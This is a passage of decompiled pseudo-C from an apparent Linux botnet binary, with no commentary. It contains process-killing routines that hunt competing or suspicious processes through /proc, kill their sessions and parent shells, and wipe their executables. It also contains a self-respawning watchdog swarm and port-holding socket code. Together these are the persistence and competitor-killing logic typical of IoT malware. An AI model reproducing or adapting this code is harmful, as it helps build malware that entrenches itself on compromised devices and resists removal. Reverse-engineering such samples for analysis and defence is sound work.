            *param_3 = local_40[2];
            *param_4 = local_40[3];
            return 0;
          }
        }
      }
    }
  }
  return 0xffffffff;
}

// ---- ntk_kick_session @ 00032b7c ----
void ntk_kick_session(undefined4 param_1)

{
  undefined *puVar1;
  DIR *pDVar2;
  dirent64 *pdVar3;
  __pid_t _Var4;
  int iVar5;
  int iVar6;
  int iVar7;
  int local_68 [8];
  int local_48 [6];
  int local_30;
  
  local_48[4] = 0;
  local_48[3] = 0;
  local_48[2] = 0;
  ntk_stat_sgrp_constprop_0(param_1,local_48 + 4,local_48 + 3,local_48 + 2);
  iVar7 = local_48[2];
  if ((local_48[2] != 0) &&
     (pDVar2 = opendir(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2918),
     pDVar2 != (DIR *)0x0)) {
    while (pdVar3 = readdir64(pDVar2), pdVar3 != (dirent64 *)0x0) {
      if ((((byte)(pdVar3->d_name[0] - 0x31U) < 9) &&
          (local_30 = atoi(pdVar3->d_name), 1 < local_30)) && (_Var4 = getpid(), _Var4 != local_30))
      {
        local_48[0] = 0;
        local_68[0] = 0;
        iVar5 = ntk_stat_sgrp_constprop_0(local_30,local_48 + 1,local_48,local_68);
        if ((iVar5 == 0) && (iVar7 == local_68[0])) {
          kill(local_30,9);
          ntk_ring_add(local_30);
        }
      }
    }
    closedir(pDVar2);
  }
  iVar7 = local_48[4];
  if ((1 < local_48[4]) && (_Var4 = getpgrp(), iVar7 != _Var4)) {
    kill(-iVar7,9);
    ntk_ring_add(iVar7);
  }
  iVar7 = local_48[3];
  if ((1 < local_48[3]) &&
     (pDVar2 = opendir(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2918),
     pDVar2 != (DIR *)0x0)) {
    while (pdVar3 = readdir64(pDVar2), pdVar3 != (dirent64 *)0x0) {
      if ((((byte)(pdVar3->d_name[0] - 0x31U) < 9) && (iVar5 = atoi(pdVar3->d_name), 1 < iVar5)) &&
         (_Var4 = getpid(), _Var4 != iVar5)) {
        local_48[1] = 0;
        local_48[0] = 0;
        local_68[0] = 0;
        iVar6 = ntk_stat_sgrp_constprop_0(iVar5,local_48 + 1,local_48,local_68);
        if ((iVar6 == 0) && (iVar7 == local_48[0])) {
          kill(iVar5,9);
          ntk_ring_add(iVar5);
        }
      }
    }
    closedir(pDVar2);
  }
  _Var4 = ntk_ppid(param_1);
  puVar1 = PTR_DAT_0008ffd0;
  iVar7 = 0xb;
  while( true ) {
    if (_Var4 < 2) {
      return;
    }
    iVar5 = ntk_our_tree(_Var4);
    iVar7 = iVar7 + -1;
    if (iVar5 != 0) {
      return;
    }
    if (iVar7 == 0) {
      return;
    }
    iVar5 = read_comm_by_pid(_Var4,local_68,0x20);
    if ((iVar5 != 0) &&
       (((iVar5 = util_strcmp(local_68,puVar1 + -0x747c), iVar5 != 0 ||
         (iVar5 = util_strcmp(local_68,PTR_DAT_0008ffd0 + -0x7048), iVar5 != 0)) ||
        ((iVar5 = util_strcmp(local_68,PTR_DAT_0008ffd0 + -0x703c), iVar5 != 0 ||
         ((((iVar5 = util_strcmp(local_68,PTR_DAT_0008ffd0 + -0x7034), iVar5 != 0 ||
            (iVar5 = util_strcmp(local_68,PTR_DAT_0008ffd0 + -0x4814), iVar5 != 0)) ||
           (iVar5 = util_strcmp(local_68,PTR_DAT_0008ffd0 + -0x4dc0), iVar5 != 0)) ||
          ((iVar5 = util_strcmp(local_68,PTR_DAT_0008ffd0 + -0x7028), iVar5 != 0 ||
           (iVar5 = util_strcmp(local_68,PTR_DAT_0008ffd0 + -0x7020), iVar5 != 0)))))))))) break;
    _Var4 = ntk_ppid(_Var4);
    if (_Var4 < 2) {
      return;
    }
  }
  kill(_Var4,9);
  ntk_ring_add(_Var4);
  return;
}

// ---- ntk_inspect_pid @ 000330a8 ----

byte ntk_inspect_pid(int param_1)

{
  bool bVar1;
  bool bVar2;
  bool bVar3;
  undefined *puVar4;
  char cVar5;
  char cVar6;
  int iVar7;
  __pid_t _Var8;
  char *pcVar9;
  int iVar10;
  size_t sVar11;
  int iVar12;
  bool bVar13;
  byte bVar14;
  undefined *puVar15;
  char local_30f0 [4096];
  char local_20f0 [4096];
  char local_10f0 [4096];
  char local_f0 [128];
  char local_70 [64];
  char *local_30;
  code *local_2c;
  
  if (param_1 < 2) {
    return 0;
  }
  iVar7 = ntk_self_pid();
  if (iVar7 != 0) {
    return 0;
  }
  _Var8 = getppid();
  if (_Var8 == param_1) {
    return 0;
  }
  local_10f0[0] = '\0';
  local_70[0] = '\0';
  local_20f0[0] = '\0';
  ntk_read_exe_constprop_0(param_1,local_10f0);
  read_comm_by_pid(param_1,local_70,0x40);
  ntk_read_cmdline(param_1,local_20f0,0x1000);
  if ((local_10f0[0] != '\0') && (iVar7 = ntk_own_path(local_10f0), iVar7 != 0)) {
    return 0;
  }
  if (((local_20f0[0] != '\0') && (iVar7 = ntk_our_tree(param_1), iVar7 == 0)) &&
     (iVar7 = ntk_hostile_intent(param_1,local_20f0), iVar7 != 0)) {
    ntk_kick_session(param_1);
    bVar14 = 1;
    goto LAB_0003367c;
  }
  if ((local_70[0] != '\0') && (iVar7 = ntk_kthread_prefix(local_70), iVar7 != 0)) {
    iVar7 = ntk_fake_kthread(param_1,local_70);
    bVar14 = 1;
    if (iVar7 != 0) goto LAB_0003367c;
  }
  cVar6 = local_70[0];
  cVar5 = local_10f0[0];
  if (local_70[0] == '\0') {
    if (local_10f0[0] != '\0') goto LAB_0003330c;
LAB_000339a0:
    puVar15 = PTR_PTR_0008ff24;
    iVar7 = ntk_black_match(local_70,PTR_PTR_0008ff24 + -700);
    bVar13 = true;
    if (iVar7 == 0) {
      iVar7 = ntk_black_match(local_10f0,puVar15 + -700);
      bVar13 = iVar7 != 0;
    }
    iVar7 = ntk_black_match(local_70,puVar15 + -700);
    if (iVar7 == 0) {
      iVar7 = ntk_black_match(local_10f0,puVar15 + -700);
      if (iVar7 == 0) {
        ntk_black_match(local_20f0,puVar15 + -700);
      }
    }
    puVar15 = PTR_PTR_0008ff24;
    iVar7 = ntk_black_match(local_70,PTR_PTR_0008ff24 + -0x2e0);
    if (iVar7 == 0) {
      ntk_black_match(local_10f0,puVar15 + -0x2e0);
    }
    iVar7 = ntk_ppid(param_1);
    iVar10 = ntk_sysdaemon(local_70);
    if (iVar10 == 0) {
LAB_00033ab0:
      bVar1 = iVar7 == 1;
      bVar3 = false;
    }
    else {
      iVar10 = ntk_verify_daemon_exe(local_70,local_10f0);
      bVar3 = true;
      if (iVar10 == 0) goto LAB_00033ab0;
      bVar1 = true;
    }
    bVar2 = false;
    if (local_10f0[0] != '\0') {
      sVar11 = strlen(local_10f0);
      iVar7 = is_system_path(local_10f0,sVar11);
      bVar2 = iVar7 != 0;
    }
    if (bVar1) {
      if (!bVar13) {
        return 0;
      }
LAB_00033b10:
      if ((bVar2) && (local_10f0[0] != '\0')) {
        iVar7 = ntk_hostile_exe(local_10f0);
        if (iVar7 == 0) {
          return 0;
        }
LAB_00033488:
        if (((local_10f0[0] != '\0') && (iVar7 = ntk_hostile_exe(local_10f0), iVar7 == 0)) &&
           (bVar3)) {
          return 0;
        }
      }
    }
    else {
      if (bVar13) goto LAB_00033b10;
      if (bVar2) goto LAB_00033488;
    }
    if ((local_70[0] != '\0') && (iVar7 = ntk_kthread_prefix(local_70), iVar7 != 0)) {
      iVar7 = ntk_fake_kthread(param_1,local_70);
      bVar14 = 1;
      if (iVar7 != 0) goto LAB_0003367c;
    }
    puVar15 = PTR_DAT_0008ffd0;
    if (local_10f0[0] == '\0') {
LAB_00033b38:
      local_30 = local_f0;
      snprintf(local_30,0x40,PTR_DAT_0008ffd0 + -0x6fa4,param_1);
      iVar7 = slurp_file(local_30,local_30f0,0x1000);
      iVar10 = 0;
      puVar15 = PTR_DAT_0008ffd0 + -0x6f90;
      do {
        iVar12 = iVar10;
        if (iVar7 <= iVar10) {
          return 0;
        }
        do {
          if (local_30f0[iVar12] == '\0') break;
          iVar12 = iVar12 + 1;
        } while (iVar7 != iVar12);
        if ((0xb < iVar12 - iVar10) &&
           (iVar10 = util_stristr(local_30f0 + iVar10,iVar12 - iVar10,puVar15), iVar10 != -1)) {
          bVar14 = 0;
          goto LAB_0003367c;
        }
        iVar10 = iVar12 + 1;
      } while( true );
    }
    pcVar9 = strstr(local_10f0,PTR_DAT_0008ffd0 + -0x764c);
    puVar4 = PTR_DAT_0008ffd0;
    bVar14 = 0;
    if (pcVar9 != (char *)0x0) goto LAB_0003367c;
    pcVar9 = strstr(local_10f0,PTR_DAT_0008ffd0 + -0x7570);
    if ((pcVar9 == (char *)0x0) && (iVar7 = ntk_hostile_exe(local_10f0), iVar7 == 0)) {
      if (local_10f0[0] != '\0') {
        local_f0[0] = '\0';
        local_f0[1] = '\0';
        local_f0[2] = '\0';
        local_f0[3] = '\0';
        memset(local_f0 + 4,0,0x7c);
        local_30f0[0] = '\0';
        local_30f0[1] = '\0';
        local_30f0[2] = '\0';
        local_30f0[3] = '\0';
        memset(local_30f0 + 4,0,0x7c);
        _Var8 = getpid();
        local_2c = (code *)(PTR_LAB_00090124 + 0x1e34);
        iVar7 = ntk_mnt_ns_constprop_0(_Var8,local_f0);
        if (0 < iVar7) {
          local_30 = local_30f0;
          iVar7 = (*local_2c)(param_1);
          if ((0 < iVar7) && (iVar7 = strcmp(local_f0,local_30), iVar7 != 0)) {
            pcVar9 = strstr(local_10f0,puVar15 + -0x764c);
            bVar14 = 0;
            if ((pcVar9 != (char *)0x0) ||
               ((pcVar9 = strstr(local_10f0,puVar4 + -0x7570), pcVar9 != (char *)0x0 ||
                (iVar7 = ntk_hostile_exe(local_10f0), iVar7 != 0)))) goto LAB_0003367c;
          }
        }
      }
      goto LAB_00033b38;
    }
  }
  else {
    iVar7 = ntk_kthread_prefix(local_70);
    if (iVar7 == 0) {
      if (cVar5 != '\0') goto LAB_0003330c;
LAB_00033778:
      iVar7 = ntk_sysdaemon(local_70);
      if ((iVar7 != 0) && (iVar7 = ntk_verify_daemon_exe(local_70,local_10f0), iVar7 != 0)) {
        return 0;
      }
      iVar7 = strcmp(local_70,PTR_DAT_0008ffd0 + -0x7028);
      if (iVar7 == 0) {
        return 0;
      }
      iVar7 = strcmp(local_70,PTR_DAT_0008ffd0 + -0x4dc0);
      if (iVar7 == 0) {
        return 0;
      }
      iVar7 = strcmp(local_70,PTR_DAT_0008ffd0 + -0x7004);
      if (iVar7 == 0) {
        return 0;
      }
      iVar7 = strcmp(local_70,PTR_DAT_0008ffd0 + -0x7020);
      if (iVar7 == 0) {
        return 0;
      }
      iVar7 = strcmp(local_70,PTR_DAT_0008ffd0 + -0x6ffc);
      if (iVar7 == 0) {
        return 0;
      }
      iVar7 = strcmp(local_70,PTR_DAT_0008ffd0 + -0x6ff4);
      if (iVar7 == 0) {
        return 0;
      }
      iVar7 = strcmp(local_70,PTR_DAT_0008ffd0 + -0x63dc);
      if (iVar7 == 0) {
        return 0;
      }
      if (cVar5 != '\0') {
LAB_000338a0:
        pcVar9 = strstr(local_10f0,PTR_DAT_0008ffd0 + -0x6fe8);
        if (pcVar9 != (char *)0x0) {
          return 0;
        }
        pcVar9 = strstr(local_10f0,PTR_DAT_0008ffd0 + -0x6fd8);
        if (pcVar9 != (char *)0x0) {
          return 0;
        }
        pcVar9 = strstr(local_10f0,PTR_DAT_0008ffd0 + -0x6fec);
        if (pcVar9 != (char *)0x0) {
          return 0;
        }
        pcVar9 = strstr(local_10f0,PTR_DAT_0008ffd0 + -0x6fdc);
        if (pcVar9 != (char *)0x0) {
          return 0;
        }
        pcVar9 = strstr(local_10f0,PTR_DAT_0008ffd0 + -0x6fcc);
        if (pcVar9 != (char *)0x0) {
          return 0;
        }
        pcVar9 = strstr(local_10f0,PTR_DAT_0008ffd0 + -0x6fd0);
        if (pcVar9 != (char *)0x0) {
          return 0;
        }
        pcVar9 = strstr(local_10f0,PTR_DAT_0008ffd0 + -0x6fc0);
        if (pcVar9 != (char *)0x0) {
          return 0;
        }
        pcVar9 = strstr(local_10f0,PTR_DAT_0008ffd0 + -0x6fb0);
        if (pcVar9 != (char *)0x0) {
          return 0;
        }
      }
      goto LAB_000339a0;
    }
    if (cVar5 == '\0') {
      return 0;
    }
LAB_0003330c:
    pcVar9 = strrchr(local_10f0,0x2f);
    local_30 = local_10f0;
    if (pcVar9 != (char *)0x0) {
      local_30 = pcVar9 + 1;
    }
    iVar7 = strncmp(local_30,PTR_DAT_0008ffd0 + -0x701c,5);
    if (((iVar7 != 0) && (iVar7 = strcmp(local_30,PTR_DAT_0008ffd0 + -0x7014), iVar7 != 0)) &&
       (iVar7 = strcmp(local_30,PTR_DAT_0008ffd0 + -0x700c), iVar7 != 0)) {
      if (cVar6 != '\0') goto LAB_00033778;
      goto LAB_000338a0;
    }
    if (local_20f0[0] == '\0') {
      return 0;
    }
    pcVar9 = strchr(local_20f0,0x20);
    if (pcVar9 == (char *)0x0) {
      return 0;
    }
    for (; (*pcVar9 == ' ' || (*pcVar9 == '\t')); pcVar9 = pcVar9 + 1) {
    }
    iVar7 = ntk_hostile_exe(pcVar9);
    if (iVar7 == 0) {
      iVar7 = ntk_black_match(pcVar9,PTR_PTR_0008ff24 + -700);
      bVar14 = 0;
      if (iVar7 == 0) {
        return 0;
      }
      goto LAB_0003367c;
    }
  }
  bVar14 = 0;
LAB_0003367c:
  if (local_10f0[0] == '\0') {
    bVar13 = false;
    if ((local_70[0] != '\0') &&
       (iVar7 = ntk_black_match(local_70,PTR_PTR_0008ff24 + -700), iVar7 != 0)) {
      iVar7 = ntk_sysdaemon(local_70);
      bVar13 = iVar7 == 0;
    }
  }
  else {
    iVar7 = ntk_hostile_exe(local_10f0);
    bVar13 = iVar7 != 0;
  }
  iVar7 = ntk_sysdaemon(local_70);
  if (((iVar7 != 0) && (iVar7 = ntk_verify_daemon_exe(local_70,local_10f0), iVar7 != 0)) &&
     (iVar7 = ntk_hostile_exe(local_10f0), iVar7 == 0)) {
    return 0;
  }
  return bVar13 | bVar14;
}

// ---- ntk_procdelta_thread @ 00033be4 ----

void ntk_procdelta_thread(void)

{
  undefined *puVar1;
  FILE *__stream;
  char *pcVar2;
  int iVar3;
  DIR *__dirp;
  dirent64 *pdVar4;
  int iVar5;
  __pid_t _Var6;
  int iVar7;
  long lVar8;
  char *__s2;
  undefined1 auStack_14b0 [4096];
  undefined1 auStack_4b0 [1024];
  char acStack_b0 [10];
  char acStack_a6 [118];
  code *local_30;
  code *local_2c;
  
  local_30 = (code *)(PTR_LAB_00090124 + 0x1ea8);
  __s2 = PTR_DAT_0008ffd0 + -0x6f78;
  iVar5 = -1;
  do {
    do {
      iVar7 = iVar5;
      usleep(50000);
      __stream = fopen64(PTR_DAT_0008ffd0 + -0x6f84,
                         PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21e4);
      iVar5 = iVar7;
    } while (__stream == (FILE *)0x0);
    do {
      pcVar2 = fgets_unlocked(acStack_b0,0x80,__stream);
      if (pcVar2 == (char *)0x0) {
        lVar8 = -1;
        goto LAB_00033cd4;
      }
      iVar3 = strncmp(acStack_b0,__s2,10);
    } while (iVar3 != 0);
    lVar8 = atol(acStack_a6);
LAB_00033cd4:
    fclose(__stream);
    if ((((-1 < lVar8) && (iVar5 = lVar8, iVar7 != -1)) && ((lVar8 - iVar7) - 4U < 0x1f1)) &&
       (__dirp = opendir(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2918),
       __dirp != (DIR *)0x0)) {
      while (pdVar4 = readdir64(__dirp), pdVar4 != (dirent64 *)0x0) {
        if ((((byte)(pdVar4->d_name[0] - 0x31U) < 9) && (iVar5 = atoi(pdVar4->d_name), 1 < iVar5))
           && (_Var6 = getpid(), _Var6 != iVar5)) {
          _Var6 = getppid();
          if ((_Var6 != iVar5) && (iVar7 = (*local_30)(iVar5,auStack_14b0), iVar7 != 0)) {
            iVar7 = ntk_own_path(auStack_14b0);
            if ((iVar7 == 0) &&
               (iVar7 = ntk_read_cmdline(iVar5,auStack_4b0,0x400), puVar1 = PTR_PTR_0008ff24,
               iVar7 != 0)) {
              local_2c = (code *)(PTR_LAB_00090124 + -0x1b8);
              iVar7 = ntk_black_match(auStack_4b0,PTR_PTR_0008ff24 + -700);
              if ((iVar7 != 0) || (iVar7 = (*local_2c)(auStack_14b0,puVar1 + -700), iVar7 != 0)) {
                iVar7 = ntk_our_tree(iVar5);
                if ((iVar7 == 0) && (iVar7 = ntk_hostile_intent(iVar5,auStack_4b0), iVar7 != 0)) {
                  ntk_kick_session(iVar5);
                }
                ntk_wipe_exe(iVar5);
                ntk_group_kill(iVar5);
                ntk_ring_add(iVar5);
              }
            }
          }
        }
      }
      closedir(__dirp);
      iVar5 = lVar8;
    }
  } while( true );
}

// ---- safe_kill @ 00033f3c ----

void safe_kill(int param_1,__pid_t param_2)

{
  long lVar1;
  int *piVar2;
  
  if (-1 < param_1) {
    lVar1 = syscall(0x1148,param_1,9,0,0);
    if (lVar1 == 0) goto LAB_00033f78;
    piVar2 = __errno_location();
    if (*piVar2 == 3) {
      return;
    }
  }
  kill(param_2,9);
LAB_00033f78:
  kill_process_tree(param_2);
  return;
}

// ---- swarm_child_loop @ 00033ff0 ----

void swarm_child_loop(int param_1,char *param_2,char *param_3,int param_4)

{
  bool bVar1;
  bool bVar2;
  undefined *puVar3;
  FILE *pFVar4;
  id_t __who;
  DIR *pDVar5;
  dirent64 *pdVar6;
  __pid_t _Var7;
  int iVar8;
  int iVar9;
  size_t sVar10;
  uint __pid;
  uint *puVar11;
  ssize_t sVar12;
  char *pcVar13;
  int *piVar14;
  int *piVar15;
  size_t sVar16;
  int iVar17;
  int iVar18;
  undefined *puVar19;
  int iVar20;
  uint uVar21;
  int iVar22;
  int iVar23;
  int *piVar24;
  char *pcVar25;
  int local_4198 [2048];
  char local_2198 [4096];
  char acStack_1198 [4096];
  char local_198 [256];
  char acStack_98 [64];
  int *local_58;
  uint local_54;
  code *local_50;
  uint local_4c;
  undefined *local_48;
  undefined *local_44;
  char *local_40;
  char *local_3c;
  char *local_38;
  undefined *local_34;
  undefined *local_30;
  char *local_2c;
  
  setpgid(0,0);
  pFVar4 = fopen64(PTR_DAT_0008ffd0 + -0x6f5c,PTR_DAT_0008ffd0 + -0x6f60);
  if (pFVar4 != (FILE *)0x0) {
    fputc(0x30,pFVar4);
    fclose(pFVar4);
  }
  iVar22 = 0;
  __who = getpid();
  setpriority(PRIO_PROCESS,__who,0);
  local_44 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
  pDVar5 = opendir(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2918);
  if (pDVar5 != (DIR *)0x0) {
    piVar14 = (int *)(PTR_PTR_0008ff24 + 0x4c58);
    while ((pdVar6 = readdir64(pDVar5), pdVar6 != (dirent64 *)0x0 && (iVar22 != 0x800))) {
      if ((byte)(pdVar6->d_name[0] - 0x30U) < 10) {
        iVar20 = atoi(pdVar6->d_name);
        iVar22 = iVar22 + 1;
        *piVar14 = iVar20;
        piVar14 = piVar14 + 1;
      }
    }
    closedir(pDVar5);
  }
  local_4c = 1;
  local_34 = PTR_PTR_0008ff24;
  local_54 = 0;
  local_30 = PTR_PTR_0008ff24 + 0x4c58;
  local_50 = (code *)(PTR_LAB_00090124 + 0xe38);
  do {
    do {
      do {
        usleep(200000);
        puVar3 = PTR_DAT_00090148;
        iVar20 = *(int *)(PTR_DAT_00090148 + -0x7d98);
      } while (iVar20 == 0);
      iVar17 = 0;
      if (*(int *)(iVar20 + 0x24) != 0) goto LAB_000341a8;
      _Var7 = getpid();
      *(__pid_t *)(iVar20 + param_1 * 4 + 4) = _Var7;
      pDVar5 = opendir(local_44 + -0x2918);
    } while (pDVar5 == (DIR *)0x0);
    piVar24 = local_4198;
    iVar20 = 0;
    piVar14 = piVar24;
    local_58 = piVar24;
    while ((pdVar6 = readdir64(pDVar5), pdVar6 != (dirent64 *)0x0 && (iVar20 != 0x800))) {
      if ((byte)(pdVar6->d_name[0] - 0x30U) < 10) {
        iVar17 = atoi(pdVar6->d_name);
        iVar20 = iVar20 + 1;
        *piVar14 = iVar17;
        piVar14 = piVar14 + 1;
      }
    }
    closedir(pDVar5);
    iVar17 = **(int **)(puVar3 + -0x7d98);
    bVar1 = false;
    if (1 < iVar17) {
      iVar8 = kill(iVar17,0);
      bVar1 = iVar8 != 0;
    }
    iVar8 = 0;
    do {
      if (((param_1 != iVar8) &&
          (iVar23 = *(int *)(*(int *)(puVar3 + -0x7d98) + iVar8 * 4 + 4), 1 < iVar23)) &&
         (iVar23 = kill(iVar23,0), iVar23 != 0)) goto LAB_0003447c;
      iVar8 = iVar8 + 1;
    } while (iVar8 != 6);
    if (bVar1) {
LAB_0003447c:
      local_3c = PTR_DAT_0008ffd0 + -0x709c;
      local_48 = (undefined *)0x0;
      local_38 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90;
      for (iVar8 = 0; iVar8 != iVar20; iVar8 = iVar8 + 1) {
        iVar23 = *piVar24;
        if ((1 < iVar23) && (_Var7 = getpid(), _Var7 != iVar23)) {
          piVar14 = (int *)(local_34 + 0x4c58);
          for (iVar9 = 0; iVar22 != iVar9; iVar9 = iVar9 + 1) {
            iVar18 = *piVar14;
            piVar14 = piVar14 + 1;
            if (iVar18 == iVar23) goto LAB_000345f8;
          }
          piVar15 = *(int **)(puVar3 + -0x7d98);
          piVar14 = piVar15 + 1;
          do {
            iVar9 = *piVar14;
            piVar14 = piVar14 + 1;
            if (iVar9 == iVar23) {
              bVar2 = true;
              break;
            }
            bVar2 = false;
          } while (piVar15 + 7 != piVar14);
          if ((*piVar15 == iVar23) || (iVar17 == iVar23)) {
            bVar2 = true;
          }
          iVar9 = kill(iVar23,0);
          if (iVar9 == 0) {
            local_2c = local_198;
            snprintf(local_198,0x40,local_3c,iVar23);
            local_40 = acStack_1198;
            sVar12 = readlink(local_2c,local_40,0xfff);
            if (sVar12 < 1) goto LAB_000345f8;
            local_2c = local_2198;
            sVar12 = readlink(local_38,local_2198,0xfff);
            if (0 < sVar12) {
              *(undefined1 *)((int)local_58 + sVar12 + 0x2000) = 0;
              iVar9 = strcmp(local_40,local_2c);
              if (iVar9 == 0) goto LAB_000345f8;
            }
          }
          if (!bVar2) {
            kill(iVar23,9);
            local_48 = (undefined *)0x1;
          }
        }
LAB_000345f8:
        piVar24 = piVar24 + 1;
      }
      if ((local_48 != (undefined *)0x0) && (param_4 != 0)) {
        if (bVar1) {
          puVar19 = PTR_DAT_0008ffd0 + -0x6f6c;
        }
        else {
          puVar19 = PTR_DAT_0008ffd0 + -0x6f68;
        }
        fprintf(*(FILE **)PTR_stderr_000901c4,PTR_DAT_0008ffd0 + -0x6f40,param_1,puVar19);
      }
      if (bVar1) {
        usleep(100000);
        iVar22 = kill(iVar17,0);
        if ((iVar22 != 0) && (iVar22 = access(param_3,1), iVar22 == 0)) {
          _Var7 = fork();
          if (_Var7 == 0) {
            setsid();
            execl(param_3,param_3,0);
LAB_00034704:
            iVar17 = 1;
LAB_000341a8:
            _exit(iVar17);
          }
          if ((0 < _Var7) && (*(__pid_t **)(puVar3 + -0x7d98) != (__pid_t *)0x0)) {
            **(__pid_t **)(puVar3 + -0x7d98) = _Var7;
          }
        }
      }
    }
    iVar22 = 0;
    do {
      if ((((param_1 != iVar22) &&
           (iVar17 = *(int *)(*(int *)(puVar3 + -0x7d98) + iVar22 * 4 + 4), 1 < iVar17)) &&
          (iVar8 = kill(iVar17,0), iVar8 != 0)) && (param_1 < iVar22)) {
        usleep(150000);
        iVar17 = kill(iVar17,0);
        if (iVar17 != 0) {
          _Var7 = fork();
          if (_Var7 == 0) {
            setsid();
            snprintf(local_2198,0x10,PTR_DAT_0008ffd0 + -0x6f14,iVar22);
            execl(param_2,param_2,local_2198,0);
            goto LAB_00034704;
          }
          if ((0 < _Var7) && (*(int *)(puVar3 + -0x7d98) != 0)) {
            *(__pid_t *)(*(int *)(puVar3 + -0x7d98) + iVar22 * 4 + 4) = _Var7;
          }
        }
      }
      iVar22 = iVar22 + 1;
    } while (iVar22 != 6);
    local_48 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
    pFVar4 = fopen64(PTR_DAT_0008ffd0 + -0x6f08,
                     PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21e4);
    uVar21 = 0;
    if (pFVar4 != (FILE *)0x0) {
      uVar21 = 0x811c9dc5;
      while( true ) {
        sVar10 = fread_unlocked(local_2198,1,0x1000,pFVar4);
        sVar16 = 0;
        pcVar25 = local_2198;
        if (sVar10 == 0) break;
        do {
          sVar16 = sVar16 + 1;
          uVar21 = ((int)*pcVar25 ^ uVar21) * 0x1000193;
          pcVar25 = local_2198 + sVar16;
        } while (sVar16 != sVar10);
      }
      fclose(pFVar4);
    }
    if (local_4c == 0) {
      if (((local_54 != uVar21) && (*(int *)(puVar3 + -0x7d98) != 0)) &&
         (*(uint *)(*(int *)(puVar3 + -0x7d98) + 0x20) != uVar21)) {
        pDVar5 = opendir(local_44 + -0x2918);
        if (pDVar5 != (DIR *)0x0) {
          local_54 = getpid();
          local_4c = getppid();
          local_40 = PTR_DAT_0008ffd0;
          pcVar25 = PTR_DAT_0008ffd0 + -0x6ef0;
LAB_000348fc:
          pdVar6 = readdir64(pDVar5);
          if (pdVar6 != (dirent64 *)0x0) {
            if (((((byte)(pdVar6->d_name[0] - 0x30U) < 10) &&
                 (local_3c = pdVar6->d_name, __pid = atoi(pdVar6->d_name), pcVar13 = local_3c,
                 1 < (int)__pid)) && (local_54 != __pid)) && (local_4c != __pid)) {
              iVar22 = *(int *)(puVar3 + -0x7d98);
              puVar11 = (uint *)(iVar22 + 4);
              do {
                if ((iVar22 != 0) && (__pid == *puVar11)) goto LAB_000348fc;
                puVar11 = puVar11 + 1;
              } while (puVar11 != (uint *)(iVar22 + 0x1c));
              local_3c = acStack_1198;
              snprintf(local_3c,0x1000,pcVar25,pcVar13);
              sVar12 = readlink(local_3c,local_2198,0xfff);
              if (0 < sVar12) {
                *(undefined1 *)((int)local_58 + sVar12 + 0x2000) = 0;
                local_3c = acStack_98;
                snprintf(acStack_98,0x40,local_40 + -0x7738,__pid);
                pFVar4 = fopen64(local_3c,local_48 + -0x21e4);
                if (pFVar4 != (FILE *)0x0) {
                  local_198[0] = '\0';
                  local_198[1] = '\0';
                  local_198[2] = '\0';
                  local_198[3] = '\0';
                  memset(local_198 + 4,0,0xfc);
                  pcVar13 = fgets_unlocked(local_198,0x100,pFVar4);
                  if (pcVar13 != (char *)0x0) {
                    sVar10 = strcspn(local_198,
                                     PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x27d0);
                    *(undefined1 *)((int)local_58 + sVar10 + 0x4000) = 0;
                  }
                  fclose(pFVar4);
                  pFVar4 = (FILE *)0x0;
                  pcVar13 = strdup(local_198);
                  if (pcVar13 != (char *)0x0) {
                    iVar22 = (*local_50)(pcVar13);
                    pFVar4 = (FILE *)(uint)(iVar22 != 0);
                    if (((*pcVar13 == '[') && (sVar10 = strlen(pcVar13), pcVar13[sVar10 - 1] == ']')
                        ) && (iVar22 = (*local_50)(local_2198), iVar22 != 0)) {
                      pFVar4 = (FILE *)0x1;
                    }
                    free(pcVar13);
                  }
                }
                iVar22 = (*local_50)(local_2198);
                if (iVar22 != 0 || pFVar4 != (FILE *)0x0) {
                  kill(__pid,9);
                }
              }
            }
            goto LAB_000348fc;
          }
          closedir(pDVar5);
        }
        goto LAB_00034808;
      }
    }
    else {
LAB_00034808:
      if (*(int *)(puVar3 + -0x7d98) != 0) {
        *(uint *)(*(int *)(puVar3 + -0x7d98) + 0x20) = uVar21;
      }
    }
    memcpy(local_30,local_58,iVar20 << 2);
    local_4c = 0;
    iVar22 = iVar20;
    local_54 = uVar21;
  } while( true );
}

// ---- bind_hold @ 00034bb0 ----

int bind_hold(int param_1,uint16_t param_2)

{
  int __fd;
  int iVar1;
  socklen_t __len;
  sockaddr local_40;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20 [2];
  
  __fd = socket(param_1,2,0);
  if (-1 < __fd) {
    local_20[0] = 1;
    setsockopt(__fd,0xffff,4,local_20,4);
    if (param_1 == 10) {
      local_24 = 0;
      setsockopt(__fd,0x29,0x1a,&local_24,4);
      local_40.sa_data[2] = '\0';
      local_40.sa_data[3] = '\0';
      local_40.sa_data[4] = '\0';
      local_40.sa_data[5] = '\0';
      local_40.sa_data[6] = '\0';
      local_40.sa_data[7] = '\0';
      local_40.sa_data[8] = '\0';
      local_40.sa_data[9] = '\0';
      local_40.sa_data[10] = '\0';
      local_40.sa_data[0xb] = '\0';
      local_40.sa_data[0xc] = '\0';
      local_40.sa_data[0xd] = '\0';
      local_30 = 0;
      local_2c = 0;
      local_28 = 0;
      local_40.sa_data[0] = '\0';
      local_40.sa_data[1] = '\0';
      local_40.sa_family = 10;
      local_40.sa_data._0_2_ = htons(param_2);
      __len = 0x1c;
    }
    else {
      local_40.sa_data[2] = '\0';
      local_40.sa_data[3] = '\0';
      local_40.sa_data[4] = '\0';
      local_40.sa_data[5] = '\0';
      local_40.sa_data[6] = '\0';
      local_40.sa_data[7] = '\0';
      local_40.sa_data[8] = '\0';
      local_40.sa_data[9] = '\0';
      local_40.sa_data[10] = '\0';
      local_40.sa_data[0xb] = '\0';
      local_40.sa_data[0xc] = '\0';
      local_40.sa_data[0xd] = '\0';
      local_40.sa_data[0] = '\0';
      local_40.sa_data[1] = '\0';
      local_40.sa_family = 2;
      local_40.sa_data._0_2_ = htons(param_2);
      __len = 0x10;
    }
    iVar1 = bind(__fd,&local_40,__len);
    if (-1 < iVar1) {
